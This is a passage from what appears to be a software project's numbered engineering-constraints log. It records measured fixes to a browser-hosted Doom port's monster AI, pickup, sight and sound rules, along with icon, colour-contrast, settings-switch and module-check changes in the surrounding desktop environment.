    where a player at the same x/y stands at -24, and the old code collected it across that
    136-unit gap. There is exactly one such pair on episode one's first three maps, so the reading
    is the map's and not a fixture's.

    **The bounds are ASYMMETRIC and neither edge is the other's mirror.** The toucher's whole
    height above — 56 for a player — and only 8 below, because an item is collected by a body and
    not by a pair of feet. `Math.abs(delta) > height` is the plausible wrong form and accepts an
    item 55 units down a hole; `--control reach-by-symmetric-bounds` is that world, and it moves
    exactly ONE reading. **The real map cannot reach that defect** — its one pair is 136 units
    down, past even the symmetric bound — so `pickupAcrossALedge` HOLDS under it, and the clause
    resting on the map alone would pass over it. That is why both edges of both bounds are read
    from a placed thing as well: 56 collects, 57 does not, -8 collects, -9 does not. A test written
    `>=` where the original has `>` is wrong only at the edge.

    **The corpse guard needs both arms, and one thing per arm.** The two arms first shared one
    clip, so under `--control a-corpse-collects` the live arm found it already taken and the
    reading went to 0 — the control moved both and the clause could not say whether the live half
    still worked. With a clip each the live figure is 2, which is the sharper reading: the corpse
    left its clip on the floor. Under the control it is 1, for the opposite reason, and that is
    declared as a second reading of the same defect rather than as noise.

    **Five clauses in `bench/m37-doom/controls.mjs` went red over a CORRECT engine**, and all five
    were a loose fixture the strict code found: `p.x = th.x; p.y = th.y` left `p.z` at the SPAWN
    sector's floor, which is a reader hovering at whatever height the start room happens to be.
    That was good enough only while nothing tested the vertical. `standOn` resolves the floor
    through `checkPosition`, and `clipStoodOn`/`stimStoodOn`/`dmStoodOn` are asserted beside the
    collection — without them a world where that spot is refused reports "the clip was not
    collected", which is the engine's answer for a rig that never stood anywhere.

    **A sixth fixture failed SILENTLY and only its control said so.** The deathmatch-filter clause
    asserts that a filtered item is NOT collected, so the hovering player made it pass for the
    wrong reason — and `--control filter-monsters-only`, which puts the item back, then moved
    nothing: the guard refused it in both worlds. A clause whose subject is a refusal cannot
    distinguish "refused by the filter" from "refused by something else", so `dmStoodOn` is
    asserted beside it. The base run stayed green through all of this; the control sweep is what
    found it, which is the case for sweeping every control after a change and not only the new
    ones.

    `bench/m37-doom/fight.mjs` is the gate: 87 clauses and three controls.

439. **Four sites measured a monster's distance with a real Euclidean length where Doom
    approximates.** `P_AproxDistance` (`p_maputl.c:49-57`) is

        dx = abs(dx); dy = abs(dy);
        if (dx < dy) return dx+dy-(dx>>1);
        return dx+dy-(dy>>1);

    and `p_enemy.c` and `p_mobj.c` use it at every site that compares a monster's distance against
    a threshold: `P_CheckMeleeRange` (`:183`), `P_CheckMissileRange` (`:216`),
    `P_LookForPlayers`' behind-the-back exception (`:545`) and `P_SpawnMissile`'s travel time
    (`p_mobj.c:917`). This port used `Math.hypot` at all four, so every monster read as NEARER than
    Doom thinks it is on a diagonal — it bit and fired from further out.

    **The consequence was measured before the conversion, from outside the engine, with no source
    edit**: `checkMissileRange` takes its distance as an argument, so both verdicts can be taken off
    one saved RNG index. Over three maps and 350 tics, **75 of 2,380 firing decisions flip, 3.2%**,
    and **0 of 2,380 melee-reach tests do**.

    **That zero decides the shape of every clause here.** A sample drawn from the maps agrees in
    both worlds for the melee threshold, so a census would invert, fire, and verify nothing — the
    sample has to be chosen by what the change does, which is to move a distance across a fixed
    threshold. Each fixture is a STRADDLE: a point whose true distance is inside the threshold and
    whose approximation is outside it, at dy = dx/2 where the overestimate is widest. Each asserts
    it IS a straddle first, so a later change to either the threshold or the formula cannot leave
    the clause testing a point both functions agree about. The thresholds are read off the engine
    rather than written as numbers, because a clause spelling 60 would agree with a port that moved
    the threshold and the distance together.

    **The overestimate's maximum is 11.80%, which is exactly sqrt(1.25), at dy = dx/2** —
    maximising `(1 + k/2)/sqrt(1 + k²)` gives `k = 1/2` and `sqrt(1.25)`. The measurement landing
    on the closed form is what says the transcription is right rather than merely plausible; an
    earlier hand-check put the maximum at the 45-degree diagonal and got 6.07%, which is the value
    at `k = 1` and not the maximum.

    **The look fixture measured the map before it measured the rule.** It took the first awake
    monster, and E1M1's first has no sight line at the straddle offset, so it reported "did not
    wake" in BOTH worlds and `--control distance-by-hypot` moved only one of its two declared
    readings. The candidate is now chosen by whether the spot is standable and has a clear line, and
    `lookSpotFound` is asserted beside the verdict.

    **Two sites are deliberately still `Math.hypot` and neither has a counterpart in the original.**
    `sightBetween3D`'s `span` is a slope denominator, where `P_CheckSight` uses the intercept
    FRACTION and no distance at all; and the renderer's seg length answers `R_PointToDist`, which is
    a real distance in the original too. `P_SlideMove`'s `movelen` (`p_map.c:625`) is the one
    genuine omission left, and `P_SlideMove` proper is owed as a whole.

    `bench/m37-doom/fight.mjs` is the gate: 90 clauses.

440. **A monster's chase direction is `P_NewChaseDir`'s and not an angle's, and the turnaround is
    refused everywhere until nothing else is left.** `p_enemy.c:363-489`. The port picked the
    direction whose angle was nearest the target's and then spiralled outward, which is a plausible
    invention rather than a transcription (P21). What the original does: one candidate per axis with
    a ten-unit dead zone; the DIAGONAL of the two first, by its own `diags[]` lookup; then the two
    axes in an order a `P_Random() > 200` roll may swap; then the direction the monster was already
    on; then a sweep of all eight in a randomly chosen direction — and at each of those steps the
    turnaround is excluded, taken only after every other candidate has failed.

    **The defect was measured from outside the engine before the change.** Walking E1M1's 29
    monsters at the player for 400 tics and counting direction changes that were straight reversals:
    **339 of 530, 64.0%, against 59 of 539, 10.9%, after.** That is what a reader sees as a monster
    twitching back and forth at a corner instead of coming round it. The remaining 10.9% is the
    original's own last-resort turnaround and the case where the monster was on no direction at all,
    both of which the transcription keeps.

    **The fixtures are spots chosen by how many directions step from them**, found by stepping all
    eight from a 32-unit lattice over the whole map: 8,009 of E1M1's spots are fully open, 116 have
    exactly one free direction, 175 have two. An open spot is the only place a route decision is
    visible at all — every candidate succeeds, so the outcome IS the choice and not the geometry. A
    one-way spot is the only place the last resort can be reached, and the two-way spot is where the
    refusal can be read both ways round so neither answer is the sweep's order by luck.

    **The turnaround refusal is read as one geometry twice.** The target is due west in both; the
    only difference is which way the monster was already facing. Already heading east it keeps going
    east, AWAY from its target; from no heading at all it turns and goes straight at it.

    **The `||` in the swap test is transcribed with the original's operand order, and that is
    load-bearing.** `P_Random()` is first (`p_enemy.c:408`), so the roll is read whatever the
    magnitude comparison says. Putting the comparison first reads identically, takes the swap in
    exactly the same cases, changes no direction anywhere — and skips the roll on a tall approach,
    so every later `P_Random` in the game comes from a different place in the table.
    `--control the-swap-test-reordered` is that world, and **the control first declared it on a WIDE
    fixture, where both orders read the roll and the clause proved nothing**. It is declared on
    `tallApproachReads` for that reason.

    **`P_TryWalk` sets `movedir` before it steps, and the angle is taken only if a direction
    survived.** `P_Move`'s special-line branch clears `movedir` and returns true — "something
    happened", not "the monster moved" — so an unguarded `DIRS[mo.moveDir]` indexes by -1 there.

    **Two readings hold under the wholesale control by coincidence, and that is recorded rather than
    quietly dropped.** `routeReads` holds because the invention also rolls its move counter once on
    success, and `twoWayRefusingNorth` because the angle-nearest order happens to reach the same
    direction from that spot. A reading that agrees in both worlds is not evidence about either.

    Still owed from the same function's neighbourhood: `A_Chase` turns towards its movement
    direction by 45 degrees per tic (`p_enemy.c:692-700`) where this port snaps, and `A_Chase`'s
    active sound consumes a `P_Random` that is not modelled.

    `bench/m37-doom/fight.mjs` is the gate: 99 clauses and six controls —
    `the-angle-picks-the-direction` (the tree as it shipped, 11% to 64%), `no-turnaround-refusal`,
    `no-diagonal-refusal`, `no-last-resort`, `no-dead-zone` and `the-swap-test-reordered`, each
    declaring the subset it moves.

441. **`A_Chase`'s head is four mechanisms and an order, and this port had none of them.**
    `p_enemy.c:671-775`. The order is `reactiontime`, then the threshold, then the turn, then the
    shootable-target test — and each of the four was either absent or in the wrong place.

    **The opening test is `!target || !(target->flags & MF_SHOOTABLE)`, not "is there a target".**
    A monster that kills another holds a pointer to the corpse; Doom looks all round for a player
    and, failing that, sets `spawnstate` — a monster giving up and standing still. This port tested
    only for null, so a survivor went on chasing what it had killed for ever. Measured over three
    maps with half of each level's monsters left holding a dead target, 300 tics: **13 of 15, 44 of
    47 and 46 of 49 survivors still walking at a corpse, against 0, 0 and 0 after.** This is what a
    reader reports as enemies milling about ignoring them, and infighting (437) is what made it
    common. **The reading is the PHASE and not the pointer** — `P_SetMobjState` does not clear
    `target`, so a census of dead pointers counts the correct behaviour too, and moved by 2 where
    the phase census moves by 13.

    **`A_Look` passes `allaround: false`, always** (`p_enemy.c:626`). The all-round look is
    `A_Chase`'s argument. This port had no parameter at all and stood in for it with
    `mo.health === hp` — "not yet hurt" — which is a different question: it made a monster that had
    been hurt and healed blind to its own back, and gave a re-looking monster only the 180 degrees
    in front. `lookForPlayers(world, mo, allaround)` is now the one definition, with the parameter
    the original carries. **The four-slot `lastlook` rotation collapses because there is one
    player**, and that is a multiplayer concern rather than a behaviour dropped.

    **A hurt monster's awareness comes from `P_DamageMobj`, not from a longer-sighted `A_Look`.**
    The clause that covered it was testing the invention: it subtracted a point of health, nulled
    the target and ran `A_Look`. It is now two readings, and the second is what makes the first mean
    anything — the look alone must still fail from behind, and the damage must succeed where it did.

    **`P_Move` and `P_TryWalk` set no angle; `A_Chase` turns 22.5 degrees a tic.**
    `actor->angle &= (7<<29)` snaps down to a multiple of 45 and the adjustment is `ANG90/2`, so a
    turning monster sits between two directions for a tic and takes two to come round one step.
    `delta` is a signed `int` over `angle_t`'s wraparound (`p_enemy.c:674`), so the test is the
    shortest way round. This port snapped the angle the moment a direction was taken.
    **Asserting the 45-degree grid is what a snapping port passes**, so the pair is read both ways:
    `turnsOnTheHalfGrid` HOLDS under `--control snap-to-the-direction` and only
    `offTheFortyFiveGrid` moves. A multiple of 45 is also a multiple of 22.5.

    **The active sound's `P_Random () < 3` is read even though nothing plays a sound.** `P_Random`
    is one table with one cursor, so a read nobody hears still advances it: dropping it moves every
    later roll in the game — which pain chance fires, which way a direction sweep searches, what a
    shotgun does. `world.stats.grunted` counts what would have been heard, so the read is visible
    rather than silent. `--control no-active-sound-roll` moves `offTheFortyFiveGrid` as a
    side-effect, and that coupling is the control's point.

    **The order is not cosmetic and a clause caught it.** `mo.reaction <= 0` gates the missile test,
    so decrementing it after that test instead of at the top delays every monster's first shot by a
    tic; and the threshold must count down before an early return can skip it. The first draft put
    the turn and the shootable test above the threshold block, and
    `thresholdClearedOnADeadTarget` went red over it.

    **What was measured and found FAITHFUL, so it is not to be re-investigated:** the noise alert's
    call site (`P_FireWeapon`, once, every weapon including the fist), `P_RecursiveSound`,
    `P_GroupLines`' both-sides line list, the REJECT lookup, and `thing.sector` maintenance in
    `P_TryMove`. The remaining idle monsters on E1M1 are Doom's own: with the player standing 64 to
    96 units away and firing, 23 of 29 wake; of the six, three are `MTF_AMBUSH` and blind, and three
    are out of earshot behind a shut door. The map is fully connected by two-sided lines (182 of
    182) and the flood reaches 38 of 182 from spawn because 64 of its two-sided lines have a zero
    opening.
    **0 of 9 maps draw any shootable thing from a map entry**, so 398 and 407 closed that class.

    `bench/m37-doom/fight.mjs` is the gate: 102 clauses and four controls —
    `chase-a-corpse-for-ever` (the tree as it shipped), `no-active-sound-roll`,
    `snap-to-the-direction` and `a-look-that-sees-all-round`.

442. **One application has one picture, and the two tables that decide it are keyed differently.**
    The desktop shortcut carries `Icon=doom` and resolves through `ICON_BY_NAME` to `WICON_DOOM`;
    the taskbar button and the start-menu row name a RUNNING program and resolve through
    `ICON_BY_PROG` in `src/wm/icons.mjs`, which had no `doom` row and fell back to
    `WICON_PROGRAM`. So the game wore the Freedoom wordmark on the desktop and a generic program
    box in the taskbar, which a reader meets as the application not being recognised.

    **A program is not a page.** `files` reads `row.exec` off `st.mode & 0o111`, which is false for
    a row that has not been statted, so `iconForPath` fell past `isProgram` to `WICON_GENERIC` —
    the blank document — and a `/usr/bin` listing drew every program as a text file. `mjs` is now a
    row in `ICON_BY_EXT`, because an extension answers without a stat and the picture has to be
    right before the mode is known.

    **`kindOf` already answered `APP` and that half was right** (409): the Type cell tests
    `row.argv` before `row.format`, so a launcher reads as an application and not as its bytes.
    What was wrong was only the artwork, in the two places keyed by program name and by extension.

    `scripts/mkicons.py --check` and `src/wm/icons.mjs`'s `selfTest` are unchanged by this —
    `{drawn: 12, limit: 11}` before and after — because no icon id was added, only two rows
    pointing at ids that already had artwork.
443. **A fixed-point conversion is not a unit conversion, so `P_CheckMissileRange`'s `>>= FRACBITS`
    became a divide-by-64 and every monster fired as though it were sixty-four times closer.**
    Doom's expression is: subtract 64 from the distance, subtract another 128 when the monster has
    no melee state ("no melee attack, so fire more"), convert fixed point to map units with
    `dist >>= FRACBITS`, halve for the Lost Soul, Spiderdemon and Cyberdemon, clamp to 200, and
    refuse the shot on `P_Random() < dist`. So the chance of firing is `(256 - dist) / 256`:
    certain at point blank, about one opportunity in five at 200 units and beyond.
    **This port holds map units already**, because nothing here is fixed point — so the shift has
    no work to do and transcribing it as `>> 6` divided every distance by 64. A monster 1,200 units
    away read as 18 and fired on 93% of its opportunities against Doom's 22%. The halving was
    invented in the same pass and applied to any monster with a melee attack, where Doom applies it
    to three named types.
    **What a reader sees is not a fire rate.** Measured on E1M1 with the player standing on the
    spawn: three monsters 1,171 to 1,247 units away, facing the player down an open courtyard, took
    30 of the player's health before the player had moved. The report was being damaged by nothing,
    then being shot by enemies that cannot be seen but can see the player — which is accurate. At
    1,200 units a monster is about six pixels tall, so it is drawn and unreadable, and the sightline
    is real: an independent crossing count over every linedef found 0 solid walls on each of the
    three lines, against 4 on a line the sight test correctly refuses.
    **The sight test was the first suspect and was exonerated by measurement.** The first counter
    written to check it read `L.back`, a field the parser does not publish — the linedefs are
    `right` and `left` — so every crossing counted as solid and the instrument reported 8, 11 and 12
    walls on lines that have none. A counter whose field name is wrong reports a plausible number,
    which is 353's shape one level out; what caught it was the two-sided count being zero on every
    row, a reading the map cannot produce.
    **The clause is the ratio and not the rate.** A wrong shift keeps the shape — near still fires
    more readily than far — so a clause asserting only that close monsters fire more holds in both
    worlds. `bench/m37-doom/fight.mjs` asserts point blank against across-the-level as a factor of
    four, that Doom's clamp makes 200 units and 2,000 the same roll, and
    `--control missile-range-shifted` moves all three.

444. **A map's REJECT table is part of what the map means, and the engine did not read it — but
    reading it changed no reading on E1M1, and that is the honest half.**
    `P_CheckSight` consults REJECT before it looks at a single line: one bit per ordered pair of
    sectors, `looker * numsectors + target`, and a set bit answers no with no geometry at all. The
    table is not required to be symmetric and a builder may set a bit the geometry alone would not
    justify, which is why it is the map's data and not an optimisation a port may skip.
    Freedoom's E1M1 ships 4,141 B for 182 sectors — exactly `ceil(n*n/8)`, a complete table —
    refusing 23,490 of 33,124 pairs, and `readLevel` discarded the lump.
    **It fixed nothing, measured.** From the spawn, 43 of 46 monsters are now rejected outright
    where before each cost a full sight test — but there is NO pair REJECT refuses while the
    geometry permits, sampled over every sector a monster stands in, so the verdicts agree
    everywhere and a standing player takes the same 21 health over 200 tics with the table and
    without it. The three monsters that shoot a player at the spawn are permitted by the table, by
    the geometry and by the field-of-view test, and are drawn at 6x8 px at 1,200 units: that is
    Freedoom's map, not a defect. The table is read because `P_CheckSight` reads it.
    **The clause with teeth is the length guard, and it needed a world the WAD does not supply.**
    A short lump read anyway indexes past the end, where the byte is `undefined` and
    `undefined >> k & 1` is 0 — so the table is honoured for the pairs its bytes cover and silently
    permissive for every pair after them, making a monster's sight depend on where its sector falls
    in an array order no reader can see. Measured: half a real table rejects 11,424 pairs rather
    than refusing to be used. `rejectTableFor` is the one place the test lives and
    `--control reject-read-short` patches that function, because a probe re-applying the test
    locally would assert against its own copy and pass over an engine whose guard was deleted.
    **It exposed a latent fixture defect, which is the second finding.** Sight did not read a
    sector before this, so three fixtures in `bench/m37-doom/fight.mjs` teleported the player
    without updating `sector` and no clause could see it. With the table in, those fixtures asked
    about the room the player had left and six clauses went red over correct code. The engine was
    never wrong — `tryMove` sets `sector` on every move and the frame loop re-reads it — so a
    fixture that moves a thing owes what `tryMove` does.

445. **A monster wakes by EAR as well as by eye, and this port had no sound at all — so half of
    E1M1 stood still through a firefight beside it.**
    `P_FireWeapon` ends with `P_NoiseAlert (player->mo, player->mo)`, so every shot of every
    weapon floods sound out of the player's sector; `P_RecursiveSound` carries it through each open
    two-sided line; and `A_Look` reads `actor->subsector->sector->soundtarget` BEFORE it looks at
    anything. A monster in earshot takes that target with no sight test. Without it a monster woke
    only by seeing the player, which a reader reports as enemies standing doing nothing.
    **Measured on E1M1.** A sweep of 787 standable spots: one shot wakes 12.2 monsters on average
    that sight alone would not. At the loudest, sector 19 at 1088,1624, a silent player wakes 0 and
    one pistol shot wakes 7, all by ear. A shot from the spawn reaches 58 of 182 sectors, so it is
    part of the map and not an alarm over all of it.
    **Three details are the mechanism and not decoration.** Sound crosses an OPENING, so a shut
    door stops it and the same door open does not — the test is `P_LineOpening`'s, and
    `--control sound-ignores-doors` removes it, whereupon the flood reaches all 182 sectors
    including 21 with no headroom at all. `ML_SOUNDBLOCK` costs one hop and a second stops it,
    which is how a mapper seals a vault without sealing it visually. And `validcount` is what makes
    the recursion settle: a sector is re-entered only when this flood reached it by a quieter route
    (`soundtraversed <= soundblocks + 1`), so two sectors sharing two lines do not bounce.
    **`MTF_AMBUSH` is the mapper's own exception and it is not a detail here**: 24 of E1M1's 46
    monsters carry the deaf bit, so ignoring it changes half the map's behaviour while leaving
    every sighting-based clause green. `--control deaf-monsters-hear` is that world.
    **The alert is placed after the ammunition is spent and before the shot resolves**, because a
    refused shot makes no noise — a player out of ammunition does not give their position away.
    **The sound state lives on the world and not the sector.** Doom mutates `soundtraversed`,
    `validcount` and `soundtarget` on a sector; a level here is read-only data shared between
    worlds, so the three are parallel arrays by sector index beside the world's other mutable half.
    **One clause threshold is skill-dependent and says so.** The sweep that chose the fixture ran
    at skill 3 and counted 21 hearers without sight; the rig builds at `SKILL_DEFAULT` and counts
    6. Both are correct readings of different monster sets, so the clause is written against the
    rig's own figure with the other recorded beside it.

446. **The program import allowlist stopped having one entry, and seven places in the tree said it
    had one.** A view module is named there so two programs can draw one picture from one
    expression; the claim that a program may import `/src/abi.mjs` and nothing else is now false
    wherever it is written, including three `CLAUDE.md` notes that cite it as the REASON a
    duplication cannot be closed.

    **What was added and what it costs.** `PROGRAM_IMPORTS` in `src/kernel/exec.mjs` gained
    `/src/views/wchan.mjs`. The entry is a file and never a `/src/views/` prefix, because the test
    is `includes` and a prefix is not expressible by equality — which is the property worth keeping,
    since each file is then a reviewed decision rather than a directory anyone may add to.

    **The preload requirement is a security property and not only a herd fix, and its own docstring
    does not say so.** `linkProgram` scans a program's OWN text and never its imports, so a module
    named in the allowlist that no trusted graph contains would reach a process unscanned. Importing
    it in `src/libos/process.mjs` is what puts it in the realm's module map. A view is therefore
    reviewed as untrusted-adjacent, like `src/libos/`: it may import `/src/abi.mjs` and other views,
    and its import list is checked by a reader of the allowlist or by nobody.

    **The preload is free, and the reason is the shape of the code rather than its size.** The first
    objection raised against this design was that four views would add about 183 KB to the 260 KB
    every process already preloads, a 70% rise. That used bytes as a proxy for time and the proxy is
    wrong: V8 compiles function bodies lazily. Measured under node workers, 31 reps, median, with an
    empty module as the baseline — 331 KB of view code inside function bodies costs **0.16 ms** per
    worker, and the SAME 331 KB executed at module scope costs **5.60 ms**. The rig was shown
    capable of seeing the cost before the cheap figure was believed, which is the only reason the
    cheap figure is reportable. So the constraint a view carries is about its TOP LEVEL: frozen
    tables are free, work is not, and a view that does work at module scope charges every process in
    the system for it.

    **What this reopens.** `CLAUDE.md` §Known second copies blocks three duplications on this
    allowlist having one entry — `WAITS_ON` against `ARG0_IS`, `BIN_DIR`, and `UNKNOWN_CELL`. A
    shared table in a view is now expressible, so those blockers are weaker than their text says.
    They are NOT closed here and MUST NOT be closed as a side effect of this change: the owner was
    asked about `BIN_DIR` and answered no, and a view that exists to hold a renderer is not licence
    to move a program's tables into it.

447. **A constraint's number is a substring of real measurements, so a renumbering MUST count
    needles and never replace a pattern.** The citation format is a bare integer, and this tree
    holds measured figures that contain the same digits. A `sed s/391/446/g` over the repository
    rewrites 72 substrings: 18 citations across 10 files, and 54 figures across 8 others. The
    figure count is taken over the tree as it stood at `246f476` and excludes the three occurrences
    in this paragraph, which a reader re-running the count will otherwise find as 57.

    **Where it lands, and why it is the worst available target.** 26 of the 54 are the glyph advance
    table — 13 in `src/kernel/advance.mjs` and 13 in `bench/m19-advance/table-headless.json`. The
    table is measured off a real renderer and every consumer uses it to fit text into a column, so
    a wrong figure draws a plausible picture rather than throwing. `6.3916` becomes `6.3986`: a
    MIDDLE digit, so the value stays the right magnitude and the right shape.

    **No gate catches it.** Nothing re-measures the table and compares — `grep -rn
    'decodeAdvances\|advanceWidth' scripts bench` reaches only consumers. The two copies are
    corrupted identically and by the same count, so any check that compared them would agree. The
    error is 0.007 px per character at `MONO_ADVANCE_PER_PX`'s scale, which is below every column
    clause's tolerance in this tree.

    **The measurement.** Reproduce with a script that counts, per file, the total occurrences of
    the number against the occurrences matching `\(NNN\)|constraint NNN|Constraint NNN|Since NNN|
    ^NNN\. ` — the difference is what a blind rename would rewrite. The renumbering of 391 to 446
    was done that way: a per-file expectation, checked against the file before anything was
    written, with the whole rename refused if any count disagreed. Every count matched on the first
    run, so this constraint rests on a measurement of what the naive form WOULD rewrite and not on
    an incident — which is weaker evidence than this file prefers, and is said rather than dressed
    up. The corruption has not happened here.

    **The other 28** are three result JSONs, a `busybox` line anchor in
    `docs/research/gap-07-fork.md`, and two colour matrices in `docs/designs/fidelity-first.md`.
    `docs/research/` is append-only, so a rename reaching it is a corruption of evidence and not
    only of a figure.

448. **A colour is owed a floor against what it is DRAWN ON, and two of them were derived from a
    surface they are not drawn on — so a light default made a desktop name and a selected row's
    icon unreadable, both found by a reader looking at the screen.**
    Both are the palette's own defect and neither is a scheme's: the roles were correct for the
    window body and wrong for the thing under them.
    **A desktop label sits on the WALLPAPER, which no scheme changes.** `.aero-desktop`'s gradient
    is `#3a74ab` / `#1b4a78` / `#0d2944`, and `DESKTOP_PAPER` is transparent so the label is
    composited over it. Bound to `INK`, the light scheme drew `#10212f` names there: 3.33 / 1.79 /
    1.11 against SC 1.4.3's 4.5 <https://www.w3.org/TR/WCAG22/#contrast-minimum>. `DESKTOP_INK` is
    `#fbfdff` in BOTH schemes and measures 4.83 / 8.97 / 14.53 — and so is also a floor the
    near-white it replaces never met, which was 4.18 at the top of the column.
    **No shadow, though Windows 7 draws one.** A second offset `DL_TEXT` run per label would put
    two runs of identical text under every icon, and `www/deskgrid.mjs` looks a name up by its run.
    **A dim ink on that wallpaper is not available, so the desktop LOSES the cut mark**, stated
    where the branch is: white itself clears 4.5 by 0.33 at the lightest stop, so the dimmest ink
    that still clears it is about `#f0f3f6` — a dim nobody can see.
    **A notch is a fill of the BACKGROUND over a fill of the foreground**, there being no path op,
    so the colour it takes is what is behind THAT ROW and not what the surface was cleared to. It
    read `surfacePaper()`, which is right for a row nothing was drawn under and wrong for every
    selected or lit one: a selected file got a white square cut into its dog-ear over the
    selection's green band. `behindRow` is the one expression, and it is the same decision
    `detailRow` and `cellItem` already make to draw the band itself.
    **Neither is assertable the same way, and that is why `bench/theme/legibility.py` is one probe
    with two instruments.** `Surface.report().runs` records a run's box, text and flags and NOT its
    colour, so no display-list reading of an ink exists; `rects` does carry `rgba`, so the notch is
    read off the renderer's own record (`bench/text-select/editor.py`'s precedent) where a pixel
    sample would be worst — the two colours are near-identical in brightness in the dark scheme.
    **The label's contrast is read off TWO photographs of one load**, the product and the same page
    with the desktop frame hidden (`bench/m26-desktop/probe.py`'s own `HIDE_DESKTOP_FRAME`): a pixel
    the label did not touch is identical in both, so the ink is found BY DIFFERENCE and the backdrop
    is the second photograph at the same pixel.
    **Two cheaper readings were tried and both measure nothing.** A relative reading of the canvas
    band: `getImageData` does not premultiply, so an antialiased white glyph is `255,255,255` at
    every alpha from 8 to 255 and the band's min, median and max are one number — "the ink departs
    upward from its own skirt" is 0 for a correct drawing and for the defect alike. And the
    wallpaper's DECLARED stops, parsed from the computed `background-image`: white measures 3.27
    against the top-right radial's composite and 2.45 against its raw stop, so a clause over every
    stop is RED over a correct desktop. That layer fades to transparent 74.4% of the width from its
    centre at 78%, which is to say it never reaches the icon column the labels are in. **The
    backdrop of a clause is the backdrop the subject sits on**, which is not the same statement as
    the narrowing a control's sample must not make.
    **`notch-in-the-paper` moves exactly one clause and the precision is the point.**
    `anUnselectedRowStillNotchesInThePaper` HOLDS in that world, because an unselected row's
    background IS the paper — a fix that painted every notch in the band's colour would be the same
    defect pointing the other way.

449. **A setting reaches a process by a signal and the chrome by a poll, and the two are one
    switch on screen — so a probe that reads "the screen changed" passes with either half dead.**
    `color-scheme` writes `~/.config/color-scheme` and then walks `/proc` raising `SIGUSR1`; each
    program's `poll` answers -EINTR, re-reads the file and repaints. The page cannot be signalled —
    it is not a process — so `www/shell.mjs` asks the kernel's `scheme-read` once a second and
    re-skins when the answer moves. Measured in Firefox at dpr 1, `bench/theme/firefox-switch.py`:
    the program half lands in **0.00–0.25 s** and the chrome's in **0.51–1.02 s**, which is the two
    mechanisms visible as two latencies.
    **The two halves are separable at the prompt and ENTANGLED at the tray, and that was measured
    rather than assumed.** `bench/theme/switch.py --control no-signal` was first declared to move
    only the three "a program repaints" clauses, on the theory that the chrome polls and is
    untouched. The run refused the declaration and was right: the tray row's LABEL is
    `src/bin/desktop.mjs`' own reading of the same file, re-published on -EINTR, so with no signal
    the switch offers the scheme already in force, the press writes it again, and nothing downstream
    moves — chrome included. So a switch whose label is a program's reading depends on the signal
    even though its effect does not. Seven clauses, not three.
    **`pointerAt(ev)` returns `{x, y, buttons}` and carries no `mods`.** `src/bin/control.mjs`
    tested `pointerAt(ev).mods & WPTR_DOWN`, which is `undefined & n` — always 0 — so every press
    fell through to the hover branch: the panel drew a correct row, lit it under the pointer, and
    chose nothing. A clause that the panel OPENS held throughout. `src/bin/files.mjs` reads
    `ev.mods` directly and that is the spelling.
    **A fixed sleep after a switch is an instrument that manufactures its own flake.** Three
    seconds covered the prompt every time and the control panel most of the time, because the two
    halves do not arrive in a fixed order — so one run in three scored a working panel red. The
    cure is a bounded wait on BOTH halves with each latency latched at first sighting and reported;
    a longer timer was never the answer, the panel's chrome having moved in 0.51 s against the
    prompt's 0.76 s.
    **A clause comparing two readings of "every window's body colour" passes whenever a window
    OPENED.** The editor is staged between the two readings, so the map gains a member and the
    comparison is true however the colours fall — it held under `--control no-chrome-watch`, which
    deletes the re-skin. `chrome_moved` compares the INTERSECTION and answers false for an empty
    overlap: two readings with no program in common say nothing about colour.

450. **`node --check` parses and does not execute, so a module that throws the instant it is
    evaluated is invisible to every fast gate in this repository.** Constraint 301 recorded this for
    a page's entry point and 288 for an inline module; this is the same hole one layer down, and it
    cost a desktop. A `let BAND;` placed BELOW the `bindPalette()` call that assigns it left the
    assignment inside the declaration's temporal dead zone, and `www/index.html` came up as
    `state: error` with `/www/shell.mjs did not load, so there is no desktop: Cannot access 'BAND'
    before initialization` — while `node --check`, `scripts/check_pages.py`, `scripts/check_links.py`
    and `scripts/fsfuzz.py` were all green over it. **Five modules in one change**, four of exactly
    that shape (`files`, `desktop`, `paint`, `strace`) and one importing an export the ABI does not
    have (`control`), which is the same class: a name error only a linker sees, and this project's
    linker is the browser.
    `scripts/check_modules.py` evaluates every module under `src/` and `www/*.mjs` in ONE node
    process through the m20 loader, in about a second, and its three mutants fire. **The m20 loader
    gained `/www/` for it**, which is not a widening: `www/shell.mjs` imports
    `/www/pagekernel.mjs` by the same root-relative spelling a program uses for the ABI, and the two
    prefixes together are exactly "a server-absolute path means this repository".
    **`src/kernel/` and `www/*.html` are out of scope with reasons rather than for convenience** —
    the kernel touches `self` at module scope BY DESIGN (constraint 1) and a page's inline module
    needs a DOM — and the one in-scope exemption, `src/libos/process.mjs`, names the substring of
    the throw it owes, so a module excused once that starts failing differently still fails.

451. **A count derived once and then SPELLED is a count nothing re-derives, and the sentence saying
    where it came from is what stops anyone checking.** `bench/m19a-seed/probe.py` asserted
    `walk.get("files") == 39` under a docstring reading *"39 files is `USR_ENTRIES.length`, not a
    figure chosen here."* That sentence was true when it was written and is the whole defect: it
    reads as a derivation and is a literal, so a reader who meets it stops looking. The base is 123
    rows on this branch, so the clause was wrong by 84.
    **IT IS WRONG BY A DIFFERENT AMOUNT ON EVERY BRANCH, WHICH IS WHAT MAKES IT A CLASS AND NOT AN
    INCIDENT.** Reported by the `web-os teaching gaps audit` session and not measured here: the same
    line is verbatim on its branch with 118 rows, so it is wrong by 79 there against 84 here — one
    defect, two wrong numbers, neither throwing. The fix is `base_file_count()`, which parses
    `USR_ENTRIES` at import and REFUSES on a renamed table, on zero `name:` rows and on a duplicate
    name. Proven capable of failing rather than capable of returning 123: two mutants into the real
    `src/kernel/providerfs.mjs`, each caught by its own message, tree restored.
    **AND THE PARSE MUST BE NARROWED TO THE TABLE'S BODY, which is a second false reading the first
    one hides.** Measured here: a bare `name: "` matches **132** times in
    `src/kernel/providerfs.mjs` and only **123** of them are `/usr` rows, so an un-narrowed count
    over-reports by 9 — and the peer reports 127 against 118 on its branch, 9 false positives drawn
    from a different set of rows. A count taken without narrowing is wrong on both trees, in the
    same direction, and raises nothing: it would have replaced a literal that was too small with a
    derivation that is too big, and the clause would have gone green on neither.
    **This probe is not a registered check, so no sweep said any of it.** `www/m19a.html`'s own
    `BASE_FILES` is the registered half and it failed loudly the same day (449, 450's company) —
    the difference between the two is a sweep, not a better comment.

452. **A drift gate keyed by NAME is blind to a renumber keyed by ID, and the comment saying
    otherwise named a check that did not exist.** `scripts/mkicons.py`'s `DRAWINGS` carried, for as
    long as it had more than one reader, the sentence that it and `src/libos/std.mjs`'s `ICON_ART`
    *"are checked against each other by `scripts/check.py`'s `the icon artwork covers every icon id`
    rather than kept in step by hand."* Measured: `scripts/check.py` contains neither that string
